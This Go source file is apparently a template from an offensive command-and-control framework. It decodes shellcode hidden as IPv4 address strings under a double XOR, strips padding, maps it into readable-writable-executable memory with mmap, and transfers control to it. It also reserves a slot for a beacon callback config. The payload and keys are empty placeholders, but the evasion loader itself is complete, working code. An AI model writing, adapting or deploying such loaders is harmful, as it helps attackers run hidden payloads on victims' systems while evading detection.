//go:build linux

package main

import (
	"fmt"
	"syscall"
	"unsafe"
)

// _ipv4Data holds DoubleXOR-encoded PIC as IPv4 address strings (replaced at render time).
var _ipv4Data = []string{
}

// _xorKey1 / _xorKey2 are random 32-byte XOR keys (replaced at render time).
var _xorKey1 = []byte{}
var _xorKey2 = []byte{}

// _padTail is the number of 0x90 padding bytes appended to the shellcode (replaced at render time).
var _padTail = 0

// _trailerJSON carries the beacon callback config (replaced at render time).
var _trailerJSON = []byte("__TRAILER_JSON__")

// decodeShellcode reverses the IPv4 → bytes → DoubleXOR encoding applied by renderEvasionLoader.
func decodeShellcode() []byte {
	var raw []byte
	for _, ip := range _ipv4Data {
		var a, b, c, d int
		if _, err := fmt.Sscanf(ip, "%d.%d.%d.%d", &a, &b, &c, &d); err != nil {
			continue
		}
		raw = append(raw, byte(a), byte(b), byte(c), byte(d))
	}
	if len(raw) == 0 {
		return nil
	}
	decoded := make([]byte, len(raw))
	for i := range raw {
		decoded[i] = raw[i] ^ _xorKey1[i%32] ^ _xorKey2[i%32]
	}
	if _padTail > 0 && _padTail < len(decoded) {
		decoded = decoded[:len(decoded)-_padTail]
	}
	return decoded
}

// main decodes the embedded shellcode, mmaps it as executable, and transfers control.
func main() {
	pic := decodeShellcode()
	if len(pic) == 0 {
		return
	}
	// mmap RWX memory for the shellcode.
	mem, _, errno := syscall.Syscall6(
		syscall.SYS_MMAP, 0, uintptr(len(pic)),
		syscall.PROT_READ|syscall.PROT_WRITE|syscall.PROT_EXEC,
		syscall.MAP_ANON|syscall.MAP_PRIVATE, 0, 0,
	)
	if errno != 0 {
		return
	}
	// Copy decoded shellcode into the executable page.
	dst := (*[1 << 20]byte)(unsafe.Pointer(mem))
	copy(dst[:], pic)
	// Transfer control to the shellcode via a function pointer.
	type shellcodeFn func()
	var fnPtr *shellcodeFn
	fnPtr = (*shellcodeFn)(unsafe.Pointer(&mem))
	(*fnPtr)()
}
